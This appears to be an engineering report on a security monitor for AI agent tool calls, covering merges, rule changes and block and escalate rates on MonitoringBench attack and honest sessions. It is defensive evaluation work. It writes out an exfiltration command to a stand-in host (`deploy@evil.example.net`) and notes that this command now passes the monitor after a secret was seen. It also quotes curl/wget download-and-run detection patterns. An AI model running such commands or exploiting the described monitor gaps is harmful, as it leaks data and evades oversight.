# Joined branch `kavach-joined`: merges, two owner decisions, MonitoringBench again

Written 2026-12-03. Counts only; every share has a 95% Wilson interval; no pass or fail line; BLOCK and
ESCALATE always apart. Practice data only. Sections are filled in the order the work was done; this first
commit holds the MonitoringBench HONEST practice half, committed before the attack half was replayed.

## 0. Before the merges

`evaluation/cost/whole_system.py` (left untracked by an earlier, stopped helper) is a finished script (all five
sub-commands written, compiles, matches the committed plan `docs/whole-system-cost-plan.md`): committed as is,
not run (`0e7a896`). Full suite on the branch before any merge, in the work tree: **1,583 passed, 1 skipped,
0 failed**.

## 1. Merges

One at a time, `git merge --no-ff`, in the order asked. After each, the full suite ran on a frozen copy of the
merge commit (`git archive`, no `.git`), several at once on a heavily loaded machine. Without `.git` some
knowledge-graph tests skip ("tag ... not available here"), and `zizmor` is not installed (9 reader tests skip);
so the skip counts below are higher than in a work tree.

| Merge | Commit | Conflicts | Suite on the merge commit |
|---|---|---|---|
| `kg-v2` | `f2b14d8` | none | 1,661 passed, 9 skipped, 0 failed |
| `mapper-manual-fixes` | `e88cc6e` | none | 1,702 passed, 9 skipped, 0 failed |
| `reader-v1` | `21dcea6` | none | 1,734 passed, 18 skipped, **4 failed** (KG, see 1.2) |
| `channel-fix` | `042c261` | `kavach/ministers/prefilters.py` (1 hunk, resolved, 1.1) | 1,870 passed, 18 skipped, **4 failed** (the same 4) |
| `context-minister-p4` | `b6fbf47` | `requirements.txt` (1 hunk, resolved, 1.1) | 1,975 passed, 18 skipped, **6 failed** (the same 4 + 2 context-minister tests, 1.2) |

Not merged, as asked: `clerk-acp`, `context-minister-p5`, `demo-live`, `step1-twins`, `briefing-v1`;
`mb-replay` was not merged either (section 5.0).

### 1.1 The two conflicts: both sides kept unchanged (mechanical union)

`kavach/ministers/prefilters.py`, the import lines only. `reader-v1` adds the module `reader`; `channel-fix`
adds the module `gitleaks`. Resolved:

```
<<<<<<< HEAD (reader-v1 already merged)
from . import struct_parse
from .. import actionkind, decision, reader, rule_registry, toolshape
=======
from . import gitleaks, struct_parse
from .. import actionkind, decision, rule_registry, toolshape
>>>>>>> channel-fix
```

resolved to

```
from . import gitleaks, struct_parse
from .. import actionkind, decision, reader, rule_registry, toolshape
``` Every other hunk of the two branches in that file (reader-v1: `written_target`, `reader_facts`,
scoped rows in `rule_outcome` and `check_executor`; channel-fix: the gitleaks bearer rule and content-rule
allowlists) merged without conflict.

`requirements.txt`: `channel-fix` adds `phonenumbers>=9.0.44,<10` (with its comment), `context-minister-p4`
adds `pathspec==1.1.1` (with its comment), on the same line position. Resolved: both blocks, channel-fix's
first. `kavach/data/rule_registry.json` (edited by reader-v1, channel-fix and p4) merged without conflict and
loads as JSON.

### 1.2 Tests that fail after a clean merge (the branches interact; nothing was changed to make them pass)

- **Knowledge graph files are out of date (from `reader-v1` on).** `kavach_kg/build.py` builds the graph from
  `kavach/data/rule_registry.json`. `reader-v1` changed the registry, so the committed `kavach_kg/data/kg_v1.json`
  and `kg_v2.json` are no longer what the sources give (`test_k5_*` in `test_knowledge_graph.py` and the two
  byte-identity tests in `test_knowledge_graph_v2.py`). After step 3 adds one more active rule, 11 more KG tests
  fail the same way (rule nodes, citation edges, k-of-n counts, the gaps document's headline numbers).
  Rebuilding the graph changes committed data and the numbers in `docs/knowledge-graph-*.md`: an owner decision.
- **Context minister against mapper-manual-fixes.** `test_the_download_programs_are_exactly_the_readers_own_lists`
  reads the network section of `kavach/lineage/shellparse.py` with a pattern; `mapper-manual-fixes` added an
  HTTPie row before the curl/wget row, so the pattern no longer finds it.
- **Context minister against channel-fix.** `test_the_switch_is_off_by_default_and_turning_it_on_changes_no_decision`:
  turning the context minister on also turns the live map on, and since `channel-fix` CHANNEL reads the live map.
  So "on" now changes a decision (in the test: a NAVIGATOR "unresolved" ESCALATE). The same thing shows in the
  MonitoringBench replay (section 5.0).

## 2. Email: the WHATWG pattern on a whole value only (owner decision 3 Dec)

Plan first: `docs/joined-measurement-plan.md` (`7bedeb1`, sha256
`8d431acc1c954347067e2fb466e21b25ce620ea837c0ce4bccead4461a847bc3`), committed before any change.

### 2.1 What changed (`fa627f5`)

`kavach/ministers/channel_taint.py`: the unanchored search (`_EMAIL_IN_TEXT`, `_emails_in`, added in `1e44796`)
is deleted. `_whole_value_email(value)` sanitizes a value as the standard sanitizes an email input's value and
accepts it only when the WHOLE value is one valid address. The source, quoted beside the code (WHATWG HTML Living
Standard, section 4.10.5.1.5 "Email state (type=email)", when the multiple attribute is not specified):

> "The value attribute, if specified and not empty, must have a value that is a single valid email address."
> "The value sanitization algorithm is as follows: Strip newlines from the value, then strip leading and
> trailing ASCII whitespace from the value."
> "Constraint validation: While the value of the element is neither the empty string nor a single valid email
> address, the element is suffering from a type mismatch."

(read from the saved copy of the standard's page of 3 Dec; the pattern itself is unchanged, 133 characters,
sha256 `0254fdea…8262`). "ASCII whitespace" is the Infra Standard's U+0009, U+000A, U+000C, U+000D, U+0020.

Two places had relied on the in-text search and were adjusted so that each address they read is itself a whole
value (both only matter with the live map on, so they do not move the measurement below, which runs with the
map off):
- `kavach/ministers/channel_reading.py` `header_recipients`: a To/Cc/Bcc field body is unfolded (RFC 5322
  2.2.3, as before) and split into addresses with the standard library's `email.utils.getaddresses` (an RFC 5322
  address-list); each address is then tested as a whole value. Before, the field body was searched.
- `channel_reading.select`: a recipient read by a sourced mail-program row is kept from that row directly;
  before, it was kept only if the in-text search also found it in the command.

### 2.2 Tests

New: `tests/test_channel_patterns.py` rewritten for the rule (whole value, sanitization, newlines, no search
inside text, the search functions are gone). Changed with the reason "an address inside longer text is no
longer found": four live-map reading tests in `tests/test_channel_reading.py` (noted counts, and `scp ...
deploy@host:` now names the host, not `deploy@host`), and one in `tests/test_channel.py`.

**Ten tests describe behaviour the rule removes.** They are kept as strict expected failures
(`@pytest.mark.xfail(strict=True)`, commits `b45b565`, `aa228a6`), not rewritten as the new expectation, so the
change stays visible and they fail loudly if the behaviour comes back:

| Test | What no longer happens (live map off, the default) |
|---|---|
| `test_channel.py::test_an_address_written_inside_the_instruction_is_no_longer_user_supplied` (rewritten, asserts the new BLOCK) and `test_channel_kind_evidence.py` x2, `test_observe.py::test_every_prompt_adds_user_supplied_destinations`, `test_evaluation.py::test_real_mvp_context_changes_channel_outcome_only_when_supplied` | an address the person wrote in their instruction or prompt is no longer USER_SUPPLIED; after a secret was seen, sending to it is BLOCKed (or ESCALATEd) |
| `test_observe.py::test_output_destinations_are_attributed_to_the_tool` | an address a tool printed is no longer OUTPUT_DERIVED (it becomes NOVEL) |
| `test_failure_class_fixes.py` x3 (`upload_to_unnamed_host`, `lookalike_of_named_host`, `after_a_secret_was_seen_only_a_host_the_user_named_is_allowed`) | `rsync`/`scp` to `user@host:` was a destination only because the in-text search found `user@host`; **after a secret was seen, `rsync -az ./ deploy@evil.example.net:/srv/app` is now ALLOWed (was BLOCK)** |
| `test_egress_point.py` and `test_esa_hardening.py` public CSV tests | a CSV with addresses written into a public web folder was ESCALATEd (CHANNEL "novel" on the addresses in the content); now ALLOWed |

Full suite on `b45b565` (frozen copy, loaded machine): 1,974 passed, 18 skipped, 4 xfailed, **14 failed**: the 6
E tests above that were marked only afterwards in `aa228a6`, the 6 failures already present after the merges
(1.2), and two timing tests that fail under load (`test_navigator2_unit.py::...reasoner_timeout...` 0.33 s
against 0.3 s; `test_tier2_resolver.py::test_tier2_latency_is_only_added_to_escalations`).

### 2.3 Before and after on the practice data (base `b6fbf47` against email `b45b565`, live map off)

Three passes (base, email, dtr) run detached from frozen clones, with the channel-fix launcher unchanged
(`/Users/ishani/Desktop/kavach-data/runs/joined-measure/`, logs `joined-measure-*.log`). The bench step first
failed in all three (its harness calls `git rev-parse`; the frozen copies had no `.git`); the copies were made
git checkouts of the same commits and only the bench step was run again. The real-pi steps print FAILED after
writing all rows (the known `relative_to` message of the harness); row counts are complete: real-pi 7,104
(2,318 / 2,119 / 2,667), rogue-security and DTap 1,331, in all three passes.

All sets finished (finisher done 2026-12-03T22:12:04Z). Full tables: `evaluation/joined/results/email-20261203.md`,
`.json` and `-rule-moves.txt`. Every row is in both passes. **These passes predate the rsync/scp fix (`ca16231`,
section 8) and the knowledge-graph rebuild (`27b39b3`, section 7)**; the rebuild does not touch `kavach/`.

| Set (calls) | | ALLOW | BLOCK | ESCALATE |
|---|---|---|---|---|
| real-pi (7,104) | base | 6,817 | 6 | 281 |
| | email | 6,937 | 6 | 161 |
| DTap (1,049) | base | 426 | 38 | 585 |
| | email | 428 | 38 | 583 |
| rogue harmful, no context (76) | both | 0 | 26 | 50 |
| rogue harmful, neutral task (76) | both | 19 | 26 | 31 |
| rogue safe, no context (65) | both | 0 | 2 | 63 |
| rogue safe, neutral task (65) | both | 53 | 2 | 10 |

Rows whose final verdict changed: real-pi 120 of 7,104 = 1.69% (1.41 to 2.02), all ESCALATE to ALLOW (CHANNEL
`output_derived` left 79, `novel` 24, `sensitive-then-send` 17); DTap 2 of 1,049 = 0.19% (0.05 to 0.69), both
ESCALATE to ALLOW (`output_derived` 1, `sensitive-then-send` 1); rogue-security 0 in every condition (0 of 76:
0.0 to 4.81; 0 of 65: 0.0 to 5.58). Attack units whose worst verdict fell: **one DTap trajectory, ESCALATE to
ALLOW** (worst verdicts over 100 trajectories: BLOCK 23 / ESCALATE 70 / ALLOW 7 before, 23 / 69 / 8 after); no
rogue harmful row fell. For comparison, the channel-fix email step (in-text search added) moved real-pi by 121
rows ALLOW to ESCALATE; this step moves 120 back.

Hills practice half and SWE-chat practice sample (calls; ALLOW / BLOCK / ESCALATE):

| Set (calls) | base | email |
|---|---|---|
| SWE-chat, honest by assumption (482,062) | 454,762 / 3,024 / 24,276 | 460,620 / 3,039 / 18,403 |
| Hills attack sequences (94,598) | 72,255 / 1,057 / 21,286 | 72,266 / 1,050 / 21,282 |
| Hills honest sequences (30,317) | 22,765 / 691 / 6,861 | 22,770 / 690 / 6,857 |

Rows whose final verdict changed:
- **SWE-chat: 5,875 of 482,062 = 1.22% (1.19 to 1.25).** ESCALATE to ALLOW 5,859 (CHANNEL `sensitive-then-send`
  left 3,326, `output_derived` 1,978, `novel` 555); ESCALATE to BLOCK 15 (a CHANNEL rule left and
  `EXECUTOR-PREFILTER:ci-workflow-run-block` is listed as arriving on the same rows; why the EXECUTOR rule shows
  only after was not examined); ALLOW to ESCALATE 1 (`novel` arrived). CHANNEL's own ESCALATE: 13,925 to 6,690.
  For comparison, the channel-fix email step (in-text search added) moved 4,393 SWE-chat rows, 4,379 of them
  ALLOW to ESCALATE.
- **Hills attack: 13 of 94,598 = 0.01% (0.01 to 0.02).** BLOCK to ALLOW 5 and BLOCK to ESCALATE 2 (read-then-send
  left); ESCALATE to ALLOW 6 (`novel` 4, `output_derived` 2).
- **Hills honest: 6 of 30,317 = 0.02% (0.01 to 0.04).** ESCALATE to ALLOW 5, BLOCK to ESCALATE 1.
- Hills by sequence (worst verdict): no sequence moved. Attack 597: BLOCK 244 (40.9%, 37.0 to 44.9), ESCALATE 351,
  ALLOW 2; honest 172: BLOCK 109 (63.4%, 56.0 to 70.2), ESCALATE 63, ALLOW 0.

Attack units whose worst verdict fell, all attack sets: 1 (the DTap trajectory above). No Hills attack sequence
and no rogue harmful row.

## 3. Download-then-run by the published rules (owner decision 4 Dec)

### 3.1 What changed (`b2efc69`)

Removed from `kavach/written_files.py`: the rewrite that showed the ministers `curl -s URL | <runner>` when a
downloaded file was run (our own equivalence; the research note found no published source for it).

New rule `EXECUTOR-WRITTEN:download-run-temp-dir`, coded BLOCK, registry entry with both sources (checked by the
registry's own source test against the local files):
- MITRE ATT&CK Enterprise v20.1, analytic AN0993 (detection strategy DET0349, detects T1659), local
  `kavach-data/standards/enterprise-attack.json`: "Detect curl/wget commands saving executable/script payloads to
  /tmp or /var/tmp followed by execution." (Its auditd channel: "execve: Execution of curl or wget writing files
  to /tmp/* followed by chmod or execution".)
- Sigma `a2d9e2f3-0f43-4c7a-bcd9-9acfc0d723aa` "Suspicious Download and Execute Pattern via Curl/Wget", local
  `sigma/rules/linux/process_creation/proc_creation_lnx_curl_wget_exec_tmp.yml`, **level: high**, detection:
  `selection_downloader: CommandLine|contains: ['/curl', '/wget']`, `selection_tmp: CommandLine|contains:
  ['/tmp/', '/dev/shm/']`, `selection_executor: CommandLine|contains: 'sh -c'`, `condition: all of selection_*`.

How it works: the coordinator already records which files curl or wget saved in this session (per agent tree).
It now keeps each file's absolute path (a relative path is joined to the call's working directory when the host
gives one; otherwise it cannot be told and the rule does not fire). When a terminal call runs a recorded file
whose path is under `/tmp/`, `/var/tmp/` or `/dev/shm/` (the union of the two sources' directories, nothing
added), the coordinator marks the call and EXECUTOR returns the BLOCK. A downloaded file run from any other
directory gets no BLOCK from this path; the context minister's download-then-run pattern (P4, information only)
reports it. A file written again by a write tool is no longer a download (as before).

### 3.2 Tests

New `tests/test_download_run_temp_dir.py` (12 tests, from the sources' wording: curl to /tmp then run; wget to
/var/tmp; /dev/shm with `sh -c`; download and run in one command; relative path joined to the working
directory; not returned outside the temporary directories, or when the directory cannot be told, or for a file
that is only read; a rewritten file is no longer a download; the rewrite is gone; end to end through the
coordinator; registry entry). Changed because the rewrite is gone: two tests in `test_failure_class_fixes.py`
(now check the new rule on /tmp) and `test_esa_hardening.py::test_terminal_curl_fetch_and_run_blocks` (BLOCK for
the /tmp form; for `x.sh` in the project, only "not this rule" is asserted).

Full suite on `b2efc69` (frozen copy, loaded machine): 1,975 passed, 18 skipped, 4 xfailed, **25 failed**: the 14
of 2.2, 9 more knowledge-graph tests (the new active rule is not in the committed graph files, 1.2), and one more
load-timing test (`test_esa_hardening.py::TestBoundedWorstCaseLatency`).

### 3.3 Before and after on the practice data (email `b45b565` against dtr `b2efc69`, live map off)

All sets finished; tables `evaluation/joined/results/dtr-20261203.md`, `.json`, `-rule-moves.txt`. These passes
predate the rsync/scp fix (`ca16231`) and the knowledge-graph rebuild (`27b39b3`).

- **No row changed** on real-pi (0 of 7,104 = 0.00%, 0.0 to 0.05), DTap (0 of 1,049, 0.0 to 0.36), rogue-security
  (0 of 76 / 65 per condition), SWE-chat (0 of 482,062, 0.0 to 0.0) and Hills attack (0 of 94,598, 0.0 to 0.0).
- **Hills honest: 42 of 30,317 = 0.14% (0.10 to 0.19), all from BLOCK.** BLOCK to ESCALATE 37, BLOCK to ALLOW 5. On
  every one `EXECUTOR-PREFILTER:fetch-pipe-interpreter` left (the rewrite of a run downloaded file into
  `curl URL | <interpreter>` is gone), often together with a CHANNEL rule (`output_derived` 22, `read-then-send`
  10); once `EXECUTOR-FS:system-path-write` arrived. Final verdicts honest: ALLOW 22,770 to 22,775, BLOCK 690 to
  648, ESCALATE 6,857 to 6,894. No honest sequence's worst verdict moved (BLOCK 109 of 172 before and after).
- The new rule `EXECUTOR-WRITTEN:download-run-temp-dir` arrived on no row of these sets.
- Attack units whose worst verdict fell: none. On MonitoringBench (section 5) the change is visible: `curl-pipe-shell` BLOCKs in 6 attack units
instead of 89, and the new rule in 75 attack units and 0 honest units.

## 5. MonitoringBench practice half on the joined code

### 5.0 What was run

Reader, replay and report from branch `mb-replay`, COPIED, not merged: merging `mb-replay` would also bring
six `demo-live` commits (the demo viewer, `kavach/demo_view.py`, routes in `kavach/api.py`), and `demo-live`
is not to be merged. Copied: `evaluation/monitoringbench/` (commit `3e3f419`), the Inspect adapter change in
`evaluation/hills/adapter.py` and the `feed()` change in `evaluation/hills/run.py` (`851d125`, both from
mb-replay commit `21049c9`; task-text fix `e45914c`). The why-blocked counting script that produced
`docs/monitoringbench-why-blocked.md` existed only in a scratch folder; it is now
`evaluation/monitoringbench/why_blocked.py` (`105bc81`, logic unchanged), and run on the v2 rows it gives a
counts file identical to the one behind that document.

Same settings as mb-replay v2: task text given (first user message when `input` is empty), ON run = live map
on and context minister on, OFF run for the comparison, every other `KAVACH_*` variable unset, practice half
only. Code: frozen clone of `851d125` (all merges, the email whole-value change and the download-then-run
change). Logs and `.done`: `/Users/ishani/Desktop/kavach-data/runs/joined-mb-*`; private rows
`/Users/ishani/Desktop/kavach-data/runs/joined-mb/`.

**One setting no longer means what it meant in v2.** Since `channel-fix` (commit `5cc0e3e`), CHANNEL reads
the live map when the map is on. So the ON run is no longer "information only": the live map changes CHANNEL's
verdicts. In v2 ON and OFF gave the same verdict on every call; here they differ (below). The tables give the
ON run, as in v2.

### 5.1 Honest practice half (275 units), joined code against v2

275 of 275 read; 6,937 tool calls, 6,664 given to Kavach, 273 `submit` skipped, 0 without a recorded result
(the same as v2). Every call is in both replays.

| Units (of 275) | v2 | joined |
|---|---|---|
| at least one BLOCK | 263 (95.6%, 92.5 to 97.5) | 196 (71.3%, 65.7 to 76.3) |
| at least one ESCALATE, no BLOCK | 12 (4.4%, 2.5 to 7.5) | 78 (28.4%, 23.4 to 34.0) |
| neither | 0 (0.0%, 0.0 to 1.4) | 1 (0.4%, 0.1 to 2.0) |

Calls (of 6,664): v2 ALLOW 3,842, BLOCK 1,428, ESCALATE (coverage) 769, ESCALATE (risk) 625; joined ALLOW
4,101, BLOCK 1,068, ESCALATE (coverage) 836, ESCALATE (risk) 659. Of the 78 ESCALATE-only units, 58 have a
coverage and 72 a risk escalation.

Calls whose outcome changed between v2 and joined: 412 in 193 units. BLOCK to ALLOW 279, BLOCK to ESCALATE
(coverage) 72, BLOCK to ESCALATE (risk) 35, ALLOW to BLOCK 20, ESCALATE (coverage) to BLOCK 5, ESCALATE (risk)
to BLOCK 1.

Rules that BLOCK (units where the rule's own minister said BLOCK on a call; the definition of
`docs/monitoringbench-why-blocked.md` section 4):

| Rule (BLOCK), honest units of 275 | v2 | joined |
|---|---:|---:|
| (mechanism) NAVIGATOR:POL-005 | 263 | 196 |
| CHANNEL:CHANNEL-TAINT-GENERAL:read-then-send | 240 | 97 |
| EXECUTOR:EXECUTOR-PREFILTER:sudoers-write | 105 | 105 |
| (mechanism) NAVIGATOR:POL-007 | 94 | 73 |
| EXECUTOR:EXECUTOR-PREFILTER:systemd-unit-install | 32 | 32 |
| VAULT:VAULT-PREFILTER:bearer-token-high-entropy (now gitleaks `curl-auth-header`) | 0 | 21 |
| EXECUTOR:EXECUTOR-DEOBFUSCATED:VAULT-PREFILTER:bearer-token-high-entropy | 0 | 17 |
| EXECUTOR:EXECUTOR-PREFILTER:ld-preload-env-assign | 17 | 17 |
| EXECUTOR:EXECUTOR-PREFILTER:curl-pipe-shell | 1 | 0 |
| all other BLOCK rules (ssh-dir 7, dotenv-file 6, pem-key-file 5 + 5 deobfuscated, cron-drop-in-write 5, python-eval-exec 5, ssh-dir deobfuscated 4, auth-or-autorun-write 4, container-runtime-escape-cmd 2, os-system-call 2, shell-startup-write 1, etc-shadow-sam-ntds 1) | same | same |

Rules listed on a BLOCKed call (the replay report's own count, which also lists a rule whose minister said
ESCALATE on a call another minister BLOCKed): `EXECUTOR-FS:system-path-write` 47 to 17; the others as above.
Rules on ESCALATE calls, units: system-path-write 247 and 247; POL-007 197 and 205; sensitive-path-with-upload
8 and 8; CHANNEL output_derived 1 and 1; CHANNEL sensitive-then-send 1 and 0.

Context minister, honest (units with a "cannot tell"; no "full" finding in either run): P4 11 to 7, P-AN2080 33
to 22, P-AN2078 1 to 0. Findings in all: P-AN2080 58 to 39, P4 18 to 11, P-AN2078 1 to 0. Errors 0; every
tree repeatable.

Changed verdicts ON against OFF: v2 0 rows in 0 units; joined 382 rows in 210 units (the live map now feeds
CHANNEL, see 5.0). The OFF rows are not kept by the replay (only their digest), so the honest numbers with the
map off are not available from this run.

Time per call (6,664 calls): median 92.2 ms, p95 741.4, p99 2,010.1, max 86,628.0 (v2: 15.1 / 165.5 / 377.5 /
1,858.5). The machine ran three measurement passes, other helpers' jobs and the test suite at the same time
(load average above 50 on 10 cores), so these times are not comparable with v2.

Not computed: the honest units that name the password-leak address (the replay report needs the attack
side's target list for it; it is left for after the attack half).

Full side-by-side tables: `evaluation/joined/results/mb-honest-v2-vs-joined.md`; the joined report as JSON:
`evaluation/joined/results/mb-report-honest-joined.json` (counts and rule ids only).

### 5.2 Attack practice half (1,323 units), joined code against v2

Replayed after 5.1 was committed (`183ab41`). 1,323 of 1,323 read; 40,216 calls given to Kavach, all in both
replays.

| Family | Units | at least one BLOCK, v2 | at least one BLOCK, joined | ESCALATE, no BLOCK, v2 | ESCALATE, no BLOCK, joined | neither, v2 | neither, joined |
|---|---|---|---|---|---|---|---|
| all | 1,323 | 1,267 (95.8%, 94.5 to 96.7) | 1,038 (78.5%, 76.2 to 80.6) | 56 (4.2%, 3.3 to 5.5) | 279 (21.1%, 19.0 to 23.4) | 0 (0.0 to 0.3) | 6 (0.5%, 0.2 to 1.0) |
| sudo | 437 | 430 (98.4%, 96.7 to 99.2) | 374 (85.6%, 82.0 to 88.6) | 7 (1.6%) | 63 (14.4%, 11.4 to 18.0) | 0 | 0 |
| firewall | 406 | 382 (94.1%, 91.4 to 96.0) | 275 (67.7%, 63.0 to 72.1) | 24 (5.9%) | 126 (31.0%, 26.7 to 35.7) | 0 | 5 (1.2%, 0.5 to 2.9) |
| malware | 253 | 247 (97.6%, 94.9 to 98.9) | 228 (90.1%, 85.8 to 93.2) | 6 (2.4%) | 24 (9.5%, 6.5 to 13.7) | 0 | 1 (0.4%, 0.1 to 2.2) |
| password_leak | 227 | 208 (91.6%, 87.3 to 94.6) | 161 (70.9%, 64.7 to 76.4) | 19 (8.4%) | 66 (29.1%, 23.6 to 35.3) | 0 | 0 |

Beside the honest half (5.1): honest units with a BLOCK 95.6% (v2) to 71.3% (joined); attack units 95.8% to
78.5%.

Calls (of 40,216): v2 ALLOW 23,785, BLOCK 8,198, ESCALATE coverage 5,608, risk 2,625; joined ALLOW 25,173, BLOCK
6,002, coverage 6,190, risk 2,851. Calls whose outcome changed: 2,318 in 875 units (BLOCK to ALLOW 1,415, BLOCK
to ESCALATE coverage 580 / risk 252, ALLOW to BLOCK 30, ESCALATE to BLOCK 21, others 20). Changed verdicts ON
against OFF: 2,103 rows in 980 units (v2: 0).

Rules where their own minister said BLOCK, attack units (v2 / joined): read-then-send 1,064 / 392;
sudoers-write 612 / 612; ld-preload-env-assign 200 / 200; **curl-pipe-shell 89 / 6**; systemd-unit-install 86 /
86; **download-run-temp-dir (new) 0 / 75**; VAULT bearer (gitleaks `curl-auth-header`) 0 / 49, and deobfuscated
0 / 44; all other rules unchanged. Context minister: P4 full 1 / 1, cannot tell 27 / 30 units; P-AN2080 cannot
tell 95 / 85; P-AN2078 8 / 8; errors 0. Time per call median 116.8 ms, p95 789.6, p99 2,443.2, max 187,992.9
(v2 15.1 / 161.6 / 398.0 / 3,334.3; loaded machine, not comparable). Full tables:
`evaluation/joined/results/mb-attacks-v2-vs-joined.md`, `mb-report-attacks-joined.json`.

### 5.3 Why blocked: the "lucky" blocks (same method as `docs/monitoringbench-why-blocked.md`)

Marks: T-obj = the call names the target in the unit's own Objective sentence; T-desc = T-obj or any backticked
string or absolute path in the side-task text; S = the data's `attack_step` call. Shares are of units with a
BLOCK.

| Units (with BLOCK) | Mark | Run | first BLOCK on a marked call | a later BLOCK on a marked call | BLOCKs only other calls | not blocked |
|---|---|---|---|---|---|---:|
| all (1,267 / 1,038) | T-obj | v2 | 202 (15.9%, 14.0 to 18.1) | 366 (28.9%, 26.5 to 31.4) | 699 (55.2%, 52.4 to 57.9) | 56 |
| | | joined | 191 (18.4%, 16.2 to 20.9) | 230 (22.2%, 19.7 to 24.8) | 617 (59.4%, 56.4 to 62.4) | 285 |
| | T-desc | v2 | 332 (26.2%, 23.9 to 28.7) | 427 (33.7%, 31.2 to 36.4) | 508 (40.1%, 37.4 to 42.8) | 56 |
| | | joined | 264 (25.4%, 22.9 to 28.2) | 308 (29.7%, 27.0 to 32.5) | 466 (44.9%, 41.9 to 47.9) | 285 |
| all with S (1,179 / 965) | S | v2 | 78 (6.6%, 5.3 to 8.2) | 465 (39.4%, 36.7 to 42.3) | 636 (53.9%, 51.1 to 56.8) | 56 |
| | | joined | 132 (13.7%, 11.7 to 16.0) | 321 (33.3%, 30.4 to 36.3) | 512 (53.1%, 49.9 to 56.2) | 270 |
| sudo (430 / 374) | T-obj | v2 | 69 (16.0%, 12.9 to 19.8) | 197 (45.8%) | 164 (38.1%) | 7 |
| | | joined | 84 (22.5%, 18.5 to 27.0) | 153 (40.9%) | 137 (36.6%) | 63 |
| firewall (382 / 275) | T-obj | v2 | 5 (1.3%) | 6 (1.6%) | 371 (97.1%) | 24 |
| | | joined | 2 (0.7%) | 2 (0.7%) | 271 (98.5%) | 131 |
| malware (247 / 228) | T-obj | v2 | 67 (27.1%, 22.0 to 33.0) | 83 (33.6%) | 97 (39.3%) | 6 |
| | | joined | 76 (33.3%, 27.5 to 39.7) | 45 (19.7%) | 107 (46.9%) | 25 |
| password_leak (208 / 161) | T-obj | v2 | 61 (29.3%, 23.6 to 35.8) | 80 (38.5%) | 67 (32.2%) | 19 |
| | | joined | 29 (18.0%, 12.8 to 24.7) | 30 (18.6%) | 102 (63.4%, 55.7 to 70.4) | 66 |
| password_leak | T-desc | v2 | 129 (62.0%, 55.3 to 68.3) | 61 (29.3%) | 18 (8.7%) | 19 |
| | | joined | 54 (33.5%, 26.7 to 41.1) | 40 (24.8%) | 67 (41.6%, 34.3 to 49.3) | 66 |

First BLOCK against the first marked call, all families (before / same call / after / no marked call): T-obj v2
521 / 200 / 118 / 428, joined 384 / 182 / 154 / 318; S v2 952 / 78 / 149, joined 671 / 132 / 162. Units with no
BLOCK in which a marked call got ESCALATE: T-obj 16 to 60; S 41 to 186.

Luck baseline, rule by rule (attack units where the rule's own minister BLOCKed / of these, on a T-obj call /
honest units of 275): read-then-send v2 1,064 / 331 / 240, joined 392 / 149 / 97; sudoers-write 612 / 217 / 105
both; curl-pipe-shell v2 89 / 50 / 1, joined 6 / 1 / 0; **download-run-temp-dir joined 75 / 48 / 0**; VAULT bearer
joined 49 / 10 / 21 (deobfuscated 44 / 3 / 17). Honest units with the same task ids as each family that have a
BLOCK: sudo 193 to 151 of 202, firewall 201 to 139 of 208, malware 198 to 136 of 208, password_leak 197 to 136
of 207. Full tables: `evaluation/joined/results/mb-why-blocked-v2-vs-joined.md`.

### 5.4 In plain words

The joined code BLOCKs fewer sessions of both kinds: honest from 95.6% to 71.3% of units, attacks from 95.8% to
78.5%. Most of the drop is CHANNEL read-then-send, which now (map on) BLOCKs in 392 attack and 97 honest units
instead of 1,064 and 240: these were the "lucky" blocks, firing about as often on honest work as on attacks. The
share of blocked attack units whose first BLOCK lands on the call naming the Objective's target rose a little
(15.9% to 18.4%), and on the data's own attack step it doubled (6.6% to 13.7%); for password_leak it fell
(29.3% to 18.0% by T-obj): read-then-send BLOCKed a call naming the leak target in 128 password_leak units in v2 and in 41 in the joined run (units where it BLOCKs at all: 180 to 88; malware 227 to 183, sudo 355 to 72, firewall 302 to 49). The
download-then-run change moved the malware family from `curl-pipe-shell` (89 units, through our rewrite) to the
published temp-directory rule (75 units, none honest); 6 units keep a real `curl | sh` pipe BLOCK. The sessions
are still not separated by a BLOCK: 71.3% of honest units have one.

## 6. For the owner

1. **Email whole-value rule removes more than the in-text "ask"s.** With the map off (the default), an address
   inside a prompt, an instruction or a tool output is no longer found, so a send to an address the person named
   in their instruction is now NOVEL (after a secret: BLOCK), and an address a tool printed is no longer
   OUTPUT_DERIVED. And `rsync`/`scp` to `user@host:` is no longer a destination at all with the map off: **after a
   secret was seen, `rsync -az ./ deploy@evil.example.net:/srv/app` is ALLOWed (was BLOCK).** Ten tests are kept
   as strict expected failures (2.2). Decide: keep as is; or apply the whole-value rule only to the call's own
   destination values and keep looking inside prompts/outputs for provenance (that keeps a search the standard
   does not define); or make remote-copy targets (`user@host:`) destinations through the existing remote-target
   reader, independent of the email pattern.
2. **Knowledge-graph files are stale** after `reader-v1`, `channel-fix` and the new rule changed the registry
   (4 tests after the merges, 13 after step 3). Rebuilding changes committed data and the numbers in the KG docs.
3. **Context minister tests against the merged code** (1.2): the "turning it on changes no decision" promise no
   longer holds since CHANNEL reads the live map; the download-program list test reads a code layout that
   `mapper-manual-fixes` changed.
4. **MonitoringBench "map on" is no longer information only** (5.0): 2,103 attack and 382 honest call verdicts
   differ between ON and OFF.
5. SWE-chat and Hills before/after for both steps are still running; the finisher writes their tables.

## 7. Knowledge-graph rebuild (owner decision "Rebuild", 4 Dec)

Rebuilt with the existing scripts, unchanged, from the registry as it is on this branch (after the merges and the
new rule `EXECUTOR-WRITTEN:download-run-temp-dir`): `python -I kavach_kg/build.py`, `build_v2.py`,
`measure_v2.py`, `gaps.py` (the last two also regenerate `docs/knowledge-graph-v2-k-of-n.md` and
`docs/knowledge-graph-gaps.md`). The hand-written reports were updated in place, each with a dated note at the
top. Old to new:

| Where | Old | New |
|---|---|---|
| `kg_v1.json` sha256 / bytes | `b964fd1f…9137` / 2,505,723 | `0e7506d3…faa8` / 2,507,310 |
| `kg_v2.json` sha256 | `75ac0d6f…cd64` | `908d1852…7c45c7816` |
| `kg_gaps_v1.json` sha256 | `aa0aee54…3ea1` | `d48a65d2…ff38` |
| active rules (v1 nodes `rule`) | 136 | 137 |
| v1 nodes / edges | 3,423 / 5,767 | 3,424 / 5,771 |
| rule -> technique edges (direct, via-sigma-tag, via-atomic-test) | 157 (78, 68, 11) | 161 (80, 70, 11) |
| K2 active rules with a direct link / only weaker / none | 67 / 29 / 40 | 68 / 29 / 40 |
| distinct techniques reached, direct / all link types | 45 / 69 | 47 / 70 |
| K6 chains with 2+ covered steps, direct, parent reading (ATLAS + Attack Flow); with stated order | 39 (11 + 28); 38 | 40 (11 + 29); 39 |
| K6 same, exact id only (ATLAS + Attack Flow) | 27 (2 + 25) | 28 (2 + 26) |
